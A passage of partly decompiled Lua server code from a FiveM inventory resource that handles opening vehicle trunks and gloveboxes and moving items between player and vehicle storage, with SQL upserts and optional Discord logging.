    if not A2_2 then
      L7_2 = 0
    end
    L6_2.slot = L7_2
    L5_2[A0_2] = L6_2
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:newVehicleGloveboxPlateInsert"
    L7_2 = -1
    L8_2 = A0_2
    L9_2 = A1_2
    L10_2 = A2_2
    L5_2(L6_2, L7_2, L8_2, L9_2, L10_2)
  end
  L5_2 = {}
  L6_2 = GloveBoxInventory
  L6_2 = L6_2[A0_2]
  L6_2 = L6_2.glovebox
  L5_2.glovebox = L6_2
  L6_2 = GloveBoxInventory
  L6_2 = L6_2[A0_2]
  L6_2 = L6_2.slot
  L5_2.slot = L6_2
  L6_2 = GloveBoxInventory
  L6_2 = L6_2[A0_2]
  L6_2 = L6_2.maxweight
  L5_2.maxweight = L6_2
  L5_2.plate = A0_2
  L6_2 = TriggerClientEvent
  L7_2 = "codem-inventory:client:openVehicleGlovebox"
  L8_2 = L4_2
  L9_2 = L5_2
  L6_2(L7_2, L8_2, L9_2)
end
L1_1(L2_1, L3_1)

RegisterServerEvent("codem-inventory:SwapInventoryToVehicleGlovebox")
AddEventHandler("codem-inventory:SwapInventoryToVehicleGlovebox", function(swapData)
    local playerId = source
    local identifier = Identifier[playerId]
    
    if not identifier then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.IDENTIFIERNOTFOUND)
        return
    end

    swapData.newSlot = tostring(swapData.newSlot)
    swapData.oldSlot = tostring(swapData.oldSlot)
    local plate = customToLower(swapData.plate)

    local playerInventory = PlayerServerInventory[identifier]
    if playerInventory then
        playerInventory = PlayerServerInventory[identifier].inventory
    end
    
    if not playerInventory then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.PLAYERINVENTORYNOTFOUND)
        debugprint("DIKKAT ENVANTER BULUNAMADI 880 SATIR")
        return
    end

    local item = playerInventory[swapData.oldSlot]
    if not item then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.ITEMNOTFOUNDINGIVENSLOT)
        return
    end

    if not GloveBoxInventory[plate] then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.VEHICLEPLATENOTFOUND)
        return
    end

    local gloveboxInventory = GloveBoxInventory[plate].glovebox
    if not gloveboxInventory then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.NOEMPTYSLOTAVILABLEVEHICLE)
        return
    end

    local emptySlot = FindFirstEmptySlot(gloveboxInventory, tonumber(swapData.maxslot))
    if not emptySlot then
        TriggerClientEvent("codem-inventory:client:notification", playerId, "No empty slot available in the glovebox inventory")
        return
    end

    if item.name == 'cash' then
        TriggerClientEvent("codem-inventory:client:notification", playerId, 'Shoma Nmitavanid Cash Bezarid Dakhel GloveBox')
        return
    end

    local emptySlotStr = tostring(emptySlot)
    local itemAmount = playerInventory[swapData.oldSlot].amount or 1
    local targetItem = gloveboxInventory[swapData.newSlot]

    local weightCheck = CheckInventoryWeight(gloveboxInventory, item.weight * item.amount, swapData.weight)
    if not weightCheck then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.NOEMPTYSLOTAVILABLEVEHICLEINVENTORY)
        return
    end

    if targetItem then
        if not item.unique and not targetItem.unique then
            item.slot = emptySlotStr
            gloveboxInventory[emptySlotStr] = item
            playerInventory[swapData.oldSlot] = nil
            TriggerClientEvent("codem-inventory:client:updateVehicleGloveBoxItem", -1, plate, emptySlotStr, gloveboxInventory[emptySlotStr])
        elseif item.name == targetItem.name then
            targetItem.amount = targetItem.amount + item.amount
            playerInventory[swapData.oldSlot] = nil
            TriggerClientEvent("codem-inventory:client:updateVehicleGloveBoxItem", -1, plate, swapData.newSlot, gloveboxInventory[swapData.newSlot])
        else
            item.slot = emptySlotStr
            gloveboxInventory[emptySlotStr] = item
            playerInventory[swapData.oldSlot] = nil
            swapData.newSlot = emptySlotStr
        end
    else
        item.slot = swapData.newSlot
        gloveboxInventory[swapData.newSlot] = item
        playerInventory[swapData.oldSlot] = nil
    end

    if Config.CashItem and item.name == "cash" then
        local totalCash = GetItemsTotalAmount(playerId, "cash")
        local player = GetPlayer(playerId)
        
        if Config.Framework == "qb" or Config.Framework == "oldqb" then
            player.Functions.SetMoney("cash", totalCash)
        else
            player.setMoney(tonumber(totalCash))
        end
    else
        SetInventory(playerId)
    end

    TriggerClientEvent("codem-inventory:client:notification", playerId, "Item moved successfully.")
    TriggerClientEvent("codem-inventory:client:updateVehicleGloveBoxItem", -1, plate, swapData.newSlot, gloveboxInventory[tostring(swapData.newSlot)])
    TriggerClientEvent("codem-inventory:client:removeitemtoclientInventory", playerId, swapData.oldSlot, itemAmount)
    
    UpdateVehicleGlovebox(plate, gloveboxInventory)

    if Config.UseDiscordWebhooks then
        local logData = {
            playername = GetName(playerId) .. "-" .. playerId,
            itemname = item.label,
            amount = item.amount,
            info = item.info or nil,
            reason = "Plate : " .. swapData.plate .. " " .. Locales[Config.Language].notification.INVENTORYTOGLOVEBOX
        }
        TriggerEvent("codem-inventory:CreateLog", Locales[Config.Language].notification.ADDITEMGLOVEBOX, "green", logData, playerId, "glovebox")
    end
end)

L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:server:openVehicleTrunk"
function L3_1(A0_2, A1_2, A2_2, A3_2)
  local L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2
  L4_2 = source
  L5_2 = ServerPlayerKey
  L6_2 = "CODEM"
  L7_2 = math
  L7_2 = L7_2.random
  L8_2 = 10000
  L9_2 = 999999999
  L7_2 = L7_2(L8_2, L9_2)
  L8_2 = "saas"
  L9_2 = math
  L9_2 = L9_2.random
  L10_2 = 10000
  L11_2 = 999999999
  L9_2 = L9_2(L10_2, L11_2)
  L10_2 = "KEY"
  L6_2 = L6_2 .. L7_2 .. L8_2 .. L9_2 .. L10_2
  L5_2[L4_2] = L6_2
  L5_2 = TriggerClientEvent
  L6_2 = "codem-inventory:client:setkey"
  L7_2 = L4_2
  L8_2 = ServerPlayerKey
  L8_2 = L8_2[L4_2]
  L5_2(L6_2, L7_2, L8_2)
  if not A0_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L4_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.VEHICLEPLATENOTFOUND
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = customToLower
  L6_2 = A0_2
  L5_2 = L5_2(L6_2)
  A0_2 = L5_2
  L5_2 = string
  L5_2 = L5_2.lower
  L6_2 = string
  L6_2 = L6_2.gsub
  L7_2 = A0_2
  L8_2 = "%s+"
  L9_2 = ""
  L6_2, L7_2, L8_2, L9_2, L10_2, L11_2 = L6_2(L7_2, L8_2, L9_2)
  L5_2 = L5_2(L6_2, L7_2, L8_2, L9_2, L10_2, L11_2)
  L6_2 = VehicleInventory
  L6_2 = L6_2[L5_2]
  if not L6_2 then
    L6_2 = VehicleInventory
    L7_2 = {}
    L8_2 = {}
    L7_2.glovebox = L8_2
    L8_2 = {}
    L7_2.trunk = L8_2
    L7_2.plate = L5_2
    L8_2 = A1_2 or L8_2
    if not A1_2 then
      L8_2 = 0
    end
    L7_2.maxweight = L8_2
    L8_2 = A2_2 or L8_2
    if not A2_2 then
      L8_2 = 0
    end
    L7_2.slot = L8_2
    L6_2[L5_2] = L7_2
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:newVehiclePlateInsert"
    L8_2 = -1
    L9_2 = L5_2
    L10_2 = A1_2
    L11_2 = A2_2
    L6_2(L7_2, L8_2, L9_2, L10_2, L11_2)
  end
  L6_2 = {}
  L7_2 = VehicleInventory
  L7_2 = L7_2[L5_2]
  L7_2 = L7_2.trunk
  L6_2.trunk = L7_2
  L7_2 = VehicleInventory
  L7_2 = L7_2[L5_2]
  L7_2 = L7_2.slot
  L6_2.slot = L7_2
  L7_2 = VehicleInventory
  L7_2 = L7_2[L5_2]
  L7_2 = L7_2.maxweight
  L6_2.maxweight = L7_2
  L6_2.plate = L5_2
  L7_2 = TriggerClientEvent
  L8_2 = "codem-inventory:client:openVehicleTrunk"
  L9_2 = L4_2
  L10_2 = L6_2
  L7_2(L8_2, L9_2, L10_2)
end
L1_1(L2_1, L3_1)

RegisterServerEvent("codem-inventory:SwapInventoryToVehicleTrunk")
AddEventHandler("codem-inventory:SwapInventoryToVehicleTrunk", function(swapData)
    local playerId = source
    local identifier = Identifier[playerId]
    
    if not identifier then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.IDENTIFIERNOTFOUND)
        return
    end

    swapData.newSlot = tostring(swapData.newSlot)
    swapData.oldSlot = tostring(swapData.oldSlot)
    local plate = customToLower(swapData.plate)

    local playerInventory = PlayerServerInventory[identifier]
    if playerInventory then
        playerInventory = PlayerServerInventory[identifier].inventory
    end
    
    if not playerInventory then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.PLAYERINVENTORYNOTFOUND)
        debugprint("DIKKAT ENVANTER BULUNAMADI 1006 SATIR")
        return
    end

    local item = playerInventory[swapData.oldSlot]
    if not item then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.ITEMNOTFOUNDINGIVENSLOT)
        return
    end

    if not VehicleInventory[plate] then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.VEHICLEPLATENOTFOUND)
        return
    end

    local trunkInventory = VehicleInventory[plate].trunk
    if not trunkInventory then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.NOEMPTYSLOTAVILABLEVEHICLE)
        return
    end

    local emptySlot = FindFirstEmptySlot(trunkInventory, tonumber(swapData.maxslot))
    if not emptySlot then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.NOEMPTYSLOTAVILABLEVEHICLEINVENTORY)
        return
    end

    if item.name == 'cash' then
        TriggerClientEvent("codem-inventory:client:notification", playerId, 'Shoma Nmitavanid Cash Bezarid Dakhel Sandogh')
        return
    end

    local emptySlotStr = tostring(emptySlot)
    local itemAmount = playerInventory[swapData.oldSlot].amount or 1
    local targetItem = trunkInventory[swapData.newSlot]

    local weightCheck = CheckInventoryWeight(trunkInventory, item.weight * item.amount, swapData.weight)
    if not weightCheck then
        TriggerClientEvent("codem-inventory:client:notification", playerId, Locales[Config.Language].notification.NOEMPTYSLOTAVILABLEVEHICLEINVENTORY)
        return
    end

    if targetItem then
        if not item.unique and not targetItem.unique then
            item.slot = emptySlotStr
            trunkInventory[emptySlotStr] = item
            playerInventory[swapData.oldSlot] = nil
            TriggerClientEvent("codem-inventory:client:updateVehicleTrunkItem", -1, plate, emptySlotStr, trunkInventory[emptySlotStr])
        elseif targetItem.name == item.name then
            targetItem.amount = targetItem.amount + item.amount
            playerInventory[swapData.oldSlot] = nil
            TriggerClientEvent("codem-inventory:client:updateVehicleTrunkItem", -1, plate, swapData.newSlot, trunkInventory[swapData.newSlot])
        else
            item.slot = emptySlotStr
            trunkInventory[emptySlotStr] = item
            playerInventory[swapData.oldSlot] = nil
            swapData.newSlot = emptySlotStr
        end
    else
        item.slot = swapData.newSlot
        trunkInventory[swapData.newSlot] = item
        playerInventory[swapData.oldSlot] = nil
    end

    UpdateVehicleInventory(plate, trunkInventory)

    if Config.CashItem and item.name == "cash" then
        local totalCash = GetItemsTotalAmount(playerId, "cash")
        local player = GetPlayer(playerId)
        
        if Config.Framework == "qb" or Config.Framework == "oldqb" then
            player.Functions.SetMoney("cash", totalCash)
        else
            player.setMoney(tonumber(totalCash))
        end
    else
        SetInventory(playerId)
    end

    TriggerClientEvent("codem-inventory:client:updateVehicleTrunkItem", -1, plate, swapData.newSlot, trunkInventory[tostring(swapData.newSlot)])
    TriggerClientEvent("codem-inventory:client:removeitemtoclientInventory", playerId, swapData.oldSlot, itemAmount)

    if Config.UseDiscordWebhooks then
        local logData = {
            playername = GetName(playerId) .. "-" .. playerId,
            itemname = item.label,
            amount = item.amount,
            info = item.info or nil,
            reason = "Plate : " .. plate .. " " .. Locales[Config.Language].notification.INVENTORYTOTRUNK
        }
        TriggerEvent("codem-inventory:CreateLog", Locales[Config.Language].notification.ADDITEMTRUNK, "green", logData, playerId, "trunk")
    end
end)

function L1_1(A0_2, A1_2)
  local L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2
  L2_2 = string
  L2_2 = L2_2.lower
  L3_2 = string
  L3_2 = L3_2.gsub
  L4_2 = A0_2
  L5_2 = "%s+"
  L6_2 = ""
  L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2 = L3_2(L4_2, L5_2, L6_2)
  L2_2 = L2_2(L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2)
  L3_2 = [[
        INSERT INTO codem_new_vehicleandglovebox (plate, trunk) VALUES (@plate, @trunk) ON DUPLICATE KEY UPDATE plate = @plate, trunk = @trunk
    ]]
  L4_2 = {}
  L4_2["@plate"] = L2_2
  L5_2 = json
  L5_2 = L5_2.encode
  L6_2 = A1_2
  L5_2 = L5_2(L6_2)
  L4_2["@trunk"] = L5_2
  L5_2 = pcall
  function L6_2()
    local L0_3, L1_3, L2_3
    L0_3 = UpdateInventorySql
    L1_3 = L3_2
    L2_3 = L4_2
    L0_3(L1_3, L2_3)
  end

  L5_2, L6_2 = L5_2(L6_2)
  if not L5_2 then
    L7_2 = print
    L8_2 = "UpdateVehicleInventory Error: "
    L9_2 = L6_2
    L8_2 = L8_2 .. L9_2
    L7_2(L8_2)
  end
end

UpdateVehicleInventory = L1_1
function L1_1(A0_2, A1_2)
  local L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2
  L2_2 = string
  L2_2 = L2_2.lower
  L3_2 = string
  L3_2 = L3_2.gsub
  L4_2 = A0_2
  L5_2 = "%s+"
  L6_2 = ""
  L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2 = L3_2(L4_2, L5_2, L6_2)
  L2_2 = L2_2(L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2)
  L3_2 = [[
        INSERT INTO codem_new_vehicleandglovebox (plate, glovebox) VALUES (@plate, @glovebox) ON DUPLICATE KEY UPDATE plate = @plate, glovebox = @glovebox
    ]]
  L4_2 = {}
  L4_2["@plate"] = L2_2
  L5_2 = json
  L5_2 = L5_2.encode
  L6_2 = A1_2
  L5_2 = L5_2(L6_2)
  L4_2["@glovebox"] = L5_2
  L5_2 = pcall
  function L6_2()
    local L0_3, L1_3, L2_3
    L0_3 = UpdateInventorySql
    L1_3 = L3_2
    L2_3 = L4_2
    L0_3(L1_3, L2_3)
  end

  L5_2, L6_2 = L5_2(L6_2)
  if not L5_2 then
    L7_2 = print
    L8_2 = "UpdateVehicleGlovebox Error: "
    L9_2 = L6_2
    L8_2 = L8_2 .. L9_2
    L7_2(L8_2)
  end
end

UpdateVehicleGlovebox = L1_1
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:swapVehicleTrunkToInventory"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2
  L1_2 = source
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  L3_2 = tostring
  L4_2 = A0_2.newSlot
  L3_2 = L3_2(L4_2)
  A0_2.newSlot = L3_2
  L3_2 = tostring
  L4_2 = A0_2.oldSlot
  L3_2 = L3_2(L4_2)
  A0_2.oldSlot = L3_2
  L3_2 = tostring
  L4_2 = A0_2.plate
  L3_2 = L3_2(L4_2)
  L4_2 = VehicleInventory
  L4_2 = L4_2[L3_2]
  if L4_2 then
    L4_2 = VehicleInventory
    L4_2 = L4_2[L3_2]
    L4_2 = L4_2.trunk
  end
  if not L4_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.NOEMPTYSLOTAVILABLEVEHICLE
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = A0_2.oldSlot
  L5_2 = L4_2[L5_2]
  if not L5_2 then
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:notification"
    L8_2 = L1_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
    L9_2 = L9_2.ITEMNOTFOUNDINGIVENSLOT
    L6_2(L7_2, L8_2, L9_2)
    return
  end
  if L5_2 then
    L6_2 = L5_2.type
    if "bag" == L6_2 then
      L6_2 = CheckBagItem
      L7_2 = L1_2
      L6_2 = L6_2(L7_2)
      L7_2 = tonumber
      L8_2 = L6_2
      L7_2 = L7_2(L8_2)
      L8_2 = tonumber
      L9_2 = Config
      L9_2 = L9_2.MaxBackPackItem
      L8_2 = L8_2(L9_2)
      if L7_2 > L8_2 then
        L7_2 = TriggerClientEvent
        L8_2 = "codem-inventory:client:notification"
        L9_2 = L1_2
        L10_2 = Locales
        L11_2 = Config
        L11_2 = L11_2.Language
        L10_2 = L10_2[L11_2]
        L10_2 = L10_2.notification
        L10_2 = L10_2.MAXBAGPACKITEM
        L7_2(L8_2, L9_2, L10_2)
        return
      end
    end
  end
  L6_2 = PlayerServerInventory
  L6_2 = L6_2[L2_2]
  if L6_2 then
    L6_2 = PlayerServerInventory
    L6_2 = L6_2[L2_2]
    L6_2 = L6_2.inventory
  end
  if not L6_2 then
    L7_2 = TriggerClientEvent
    L8_2 = "codem-inventory:client:notification"
    L9_2 = L1_2
    L10_2 = Locales
    L11_2 = Config
    L11_2 = L11_2.Language
    L10_2 = L10_2[L11_2]
    L10_2 = L10_2.notification
    L10_2 = L10_2.PLAYERINVENTORYNOTFOUND
    L7_2(L8_2, L9_2, L10_2)
    L7_2 = debugprint
    L8_2 = "D\196\176KKAT ENVANTER BULUNAMADI 1132 SATIR"
    L7_2(L8_2)
    return
  end
  L7_2 = FindFirstEmptySlot
  L8_2 = L6_2
  L9_2 = Config
  L9_2 = L9_2.MaxSlots
  L7_2 = L7_2(L8_2, L9_2)
  if not L7_2 then
    L8_2 = TriggerClientEvent
    L9_2 = "codem-inventory:client:notification"
    L10_2 = L1_2
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.NOEMPTYSLOTAVILABLEYOUR
    L8_2(L9_2, L10_2, L11_2)
    return
  end
  L8_2 = CheckInventoryWeight
  L9_2 = L6_2
  L10_2 = L5_2.weight
  L11_2 = L5_2.amount
  L10_2 = L10_2 * L11_2
  L11_2 = Config
  L11_2 = L11_2.MaxWeight
  L8_2 = L8_2(L9_2, L10_2, L11_2)
  if not L8_2 then
    L8_2 = TriggerClientEvent
    L9_2 = "codem-inventory:client:notification"
    L10_2 = L1_2
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.INVENTORYISFULL
    L8_2(L9_2, L10_2, L11_2)
    return
  end
  L8_2 = tostring
  L9_2 = L7_2
  L8_2 = L8_2(L9_2)
  L7_2 = L8_2
  L8_2 = A0_2.newSlot
  L8_2 = L6_2[L8_2]
  if not L8_2 then
    L8_2 = A0_2.newSlot
    L5_2.slot = L8_2
    L8_2 = A0_2.newSlot
    L6_2[L8_2] = L5_2
  else
    L8_2 = A0_2.newSlot
    L8_2 = L6_2[L8_2]
    L8_2 = L8_2.name
    L9_2 = L5_2.name
    if L8_2 == L9_2 then
      L8_2 = L5_2.unique
      if not L8_2 then
        L8_2 = A0_2.oldSlot
        L8_2 = L6_2[L8_2]
        if not L8_2 then
          goto lbl_189
        end
        L8_2 = A0_2.oldSlot
        L8_2 = L6_2[L8_2]
        L8_2 = L8_2.unique
        if not L8_2 then
          goto lbl_189
        end
      end
      L5_2.slot = L7_2
      L6_2[L7_2] = L5_2
      A0_2.newSlot = L7_2
      goto lbl_224
      ::lbl_189::
      L8_2 = A0_2.newSlot
      L8_2 = L6_2[L8_2]
      L9_2 = A0_2.newSlot
      L9_2 = L6_2[L9_2]
      L9_2 = L9_2.amount
      L10_2 = L5_2.amount
      L9_2 = L9_2 + L10_2
      L8_2.amount = L9_2
    else
      L8_2 = FindFirstEmptySlot
      L9_2 = L6_2
      L10_2 = Config
      L10_2 = L10_2.MaxSlots
      L8_2 = L8_2(L9_2, L10_2)
      if not L8_2 then
        L9_2 = TriggerClientEvent
        L10_2 = "codem-inventory:client:notification"
        L11_2 = L1_2
        L12_2 = Locales
        L13_2 = Config
        L13_2 = L13_2.Language
        L12_2 = L12_2[L13_2]
        L12_2 = L12_2.notification
        L12_2 = L12_2.FAILEDANEWSLOT
        L9_2(L10_2, L11_2, L12_2)
        return
      end
      L9_2 = tostring
      L10_2 = L8_2
      L9_2 = L9_2(L10_2)
      L8_2 = L9_2
      L5_2.slot = L8_2
      L6_2[L8_2] = L5_2
      A0_2.newSlot = L8_2
    end
  end
  ::lbl_224::
  L8_2 = Config
  L8_2 = L8_2.CashItem
  if L8_2 then
    L8_2 = L5_2.name
    if "cash" == L8_2 then
      L8_2 = AddMoney
      L9_2 = L1_2
      L10_2 = "cash"
      L11_2 = L5_2.amount
      L8_2(L9_2, L10_2, L11_2)
    end
  else
    L8_2 = SetInventory
    L9_2 = L1_2
    L8_2(L9_2)
  end
  L8_2 = A0_2.oldSlot
  L4_2[L8_2] = nil
  L8_2 = UpdateVehicleInventory
  L9_2 = A0_2.plate
  L10_2 = L4_2
  L8_2(L9_2, L10_2)
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:client:RemoveVehicleTrunkItem"
  L10_2 = -1
  L11_2 = A0_2.plate
  L12_2 = A0_2.oldSlot
  L13_2 = tostring
  L14_2 = A0_2.oldSlot
  L13_2 = L13_2(L14_2)
  L13_2 = L4_2[L13_2]
  L8_2(L9_2, L10_2, L11_2, L12_2, L13_2)
  L8_2 = TriggerClientEvent
  L9_2 = "codem-inventory:client:additem"
  L10_2 = L1_2
  L11_2 = tostring
  L12_2 = A0_2.newSlot
  L11_2 = L11_2(L12_2)
  L12_2 = tostring
  L13_2 = A0_2.newSlot
  L12_2 = L12_2(L13_2)
  L12_2 = L6_2[L12_2]
  L8_2(L9_2, L10_2, L11_2, L12_2)
  L8_2 = Config
  L8_2 = L8_2.UseDiscordWebhooks
  if L8_2 then
    L8_2 = {}
    L9_2 = GetName
    L10_2 = L1_2
    L9_2 = L9_2(L10_2)
    L10_2 = " - "
    L11_2 = L1_2
    L9_2 = L9_2 .. L10_2 .. L11_2
    L8_2.playername = L9_2
    L9_2 = L5_2.label
    L8_2.itemname = L9_2
    L9_2 = L5_2.amount
    L8_2.amount = L9_2
    L9_2 = L5_2.info
    if not L9_2 then
      L9_2 = nil
    end
    L8_2.info = L9_2
    L9_2 = "Plate : "
    L10_2 = A0_2.plate
    L11_2 = " "
    L12_2 = Locales
    L13_2 = Config
    L13_2 = L13_2.Language
    L12_2 = L12_2[L13_2]
    L12_2 = L12_2.notification
    L12_2 = L12_2.TRUNKTOINVENTORY
    L9_2 = L9_2 .. L10_2 .. L11_2 .. L12_2
    L8_2.reason = L9_2
    L9_2 = TriggerEvent
    L10_2 = "codem-inventory:CreateLog"
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.ADDITEMS
    L12_2 = "green"
    L13_2 = L8_2
    L14_2 = L1_2
    L9_2(L10_2, L11_2, L12_2, L13_2, L14_2)
  end
end

L1_1(L2_1, L3_1)
L1_1 = RegisterServerEvent
L2_1 = "codem-inventory:swapVehicleGloveboxToInventory"
function L3_1(A0_2)
  local L1_2, L2_2, L3_2, L4_2, L5_2, L6_2, L7_2, L8_2, L9_2, L10_2, L11_2, L12_2, L13_2, L14_2
  L1_2 = source
  L2_2 = Identifier
  L2_2 = L2_2[L1_2]
  if not L2_2 then
    L3_2 = TriggerClientEvent
    L4_2 = "codem-inventory:client:notification"
    L5_2 = L1_2
    L6_2 = Locales
    L7_2 = Config
    L7_2 = L7_2.Language
    L6_2 = L6_2[L7_2]
    L6_2 = L6_2.notification
    L6_2 = L6_2.IDENTIFIERNOTFOUND
    L3_2(L4_2, L5_2, L6_2)
    return
  end
  L3_2 = tostring
  L4_2 = A0_2.newSlot
  L3_2 = L3_2(L4_2)
  A0_2.newSlot = L3_2
  L3_2 = tostring
  L4_2 = A0_2.oldSlot
  L3_2 = L3_2(L4_2)
  A0_2.oldSlot = L3_2
  L3_2 = tostring
  L4_2 = A0_2.plate
  L3_2 = L3_2(L4_2)
  L4_2 = GloveBoxInventory
  L4_2 = L4_2[L3_2]
  if L4_2 then
    L4_2 = GloveBoxInventory
    L4_2 = L4_2[L3_2]
    L4_2 = L4_2.glovebox
  end
  if not L4_2 then
    L5_2 = TriggerClientEvent
    L6_2 = "codem-inventory:client:notification"
    L7_2 = L1_2
    L8_2 = Locales
    L9_2 = Config
    L9_2 = L9_2.Language
    L8_2 = L8_2[L9_2]
    L8_2 = L8_2.notification
    L8_2 = L8_2.GLOVEBOXINVENTORYNOTFOUND
    L5_2(L6_2, L7_2, L8_2)
    return
  end
  L5_2 = A0_2.oldSlot
  L5_2 = L4_2[L5_2]
  if not L5_2 then
    L6_2 = TriggerClientEvent
    L7_2 = "codem-inventory:client:notification"
    L8_2 = L1_2
    L9_2 = Locales
    L10_2 = Config
    L10_2 = L10_2.Language
    L9_2 = L9_2[L10_2]
    L9_2 = L9_2.notification
    L9_2 = L9_2.ITEMNOTFOUNDINGIVENSLOT
    L6_2(L7_2, L8_2, L9_2)
    return
  end
  if L5_2 then
    L6_2 = L5_2.type
    if "bag" == L6_2 then
      L6_2 = CheckBagItem
      L7_2 = L1_2
      L6_2 = L6_2(L7_2)
      L7_2 = tonumber
      L8_2 = L6_2
      L7_2 = L7_2(L8_2)
      L8_2 = tonumber
      L9_2 = Config
      L9_2 = L9_2.MaxBackPackItem
      L8_2 = L8_2(L9_2)
      if L7_2 > L8_2 then
        L7_2 = TriggerClientEvent
        L8_2 = "codem-inventory:client:notification"
        L9_2 = L1_2
        L10_2 = Locales
        L11_2 = Config
        L11_2 = L11_2.Language
        L10_2 = L10_2[L11_2]
        L10_2 = L10_2.notification
        L10_2 = L10_2.MAXBAGPACKITEM
        L7_2(L8_2, L9_2, L10_2)
        return
      end
    end
  end
  L6_2 = PlayerServerInventory
  L6_2 = L6_2[L2_2]
  if L6_2 then
    L6_2 = PlayerServerInventory
    L6_2 = L6_2[L2_2]
    L6_2 = L6_2.inventory
  end
  if not L6_2 then
    L7_2 = TriggerClientEvent
    L8_2 = "codem-inventory:client:notification"
    L9_2 = L1_2
    L10_2 = Locales
    L11_2 = Config
    L11_2 = L11_2.Language
    L10_2 = L10_2[L11_2]
    L10_2 = L10_2.notification
    L10_2 = L10_2.PLAYERINVENTORYNOTFOUND
    L7_2(L8_2, L9_2, L10_2)
    L7_2 = debugprint
    L8_2 = "D\196\176KKAT ENVANTER BULUNAMADI 1214 SATIR"
    L7_2(L8_2)
    return
  end
  L7_2 = FindFirstEmptySlot
  L8_2 = L6_2
  L9_2 = Config
  L9_2 = L9_2.MaxSlots
  L7_2 = L7_2(L8_2, L9_2)
  if not L7_2 then
    L8_2 = TriggerClientEvent
    L9_2 = "codem-inventory:client:notification"
    L10_2 = L1_2
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.NOEMPTYSLOTAVILABLEYOUR
    L8_2(L9_2, L10_2, L11_2)
    return
  end
  L8_2 = CheckInventoryWeight
  L9_2 = L6_2
  L10_2 = L5_2.weight
  L11_2 = L5_2.amount
  L10_2 = L10_2 * L11_2
  L11_2 = Config
  L11_2 = L11_2.MaxWeight
  L8_2 = L8_2(L9_2, L10_2, L11_2)
  if not L8_2 then
    L8_2 = TriggerClientEvent
    L9_2 = "codem-inventory:client:notification"
    L10_2 = L1_2
    L11_2 = Locales
    L12_2 = Config
    L12_2 = L12_2.Language
    L11_2 = L11_2[L12_2]
    L11_2 = L11_2.notification
    L11_2 = L11_2.INVENTORYISFULL
    L8_2(L9_2, L10_2, L11_2)
    return
  end
  L8_2 = tostring
  L9_2 = L7_2
  L8_2 = L8_2(L9_2)
  L7_2 = L8_2
  L8_2 = A0_2.newSlot
  L8_2 = L6_2[L8_2]
  if not L8_2 then
    L8_2 = A0_2.newSlot
    L5_2.slot = L8_2
    L8_2 = A0_2.newSlot
    L6_2[L8_2] = L5_2
  else
    L8_2 = A0_2.newSlot
    L8_2 = L6_2[L8_2]
    L8_2 = L8_2.name
    L9_2 = L5_2.name
    if L8_2 == L9_2 then
      L8_2 = L5_2.unique
      if not L8_2 then
        L8_2 = A0_2.oldSlot
        L8_2 = L6_2[L8_2]
        if not L8_2 then
          goto lbl_189
        end
        L8_2 = A0_2.oldSlot
        L8_2 = L6_2[L8_2]
        L8_2 = L8_2.unique
        if not L8_2 then
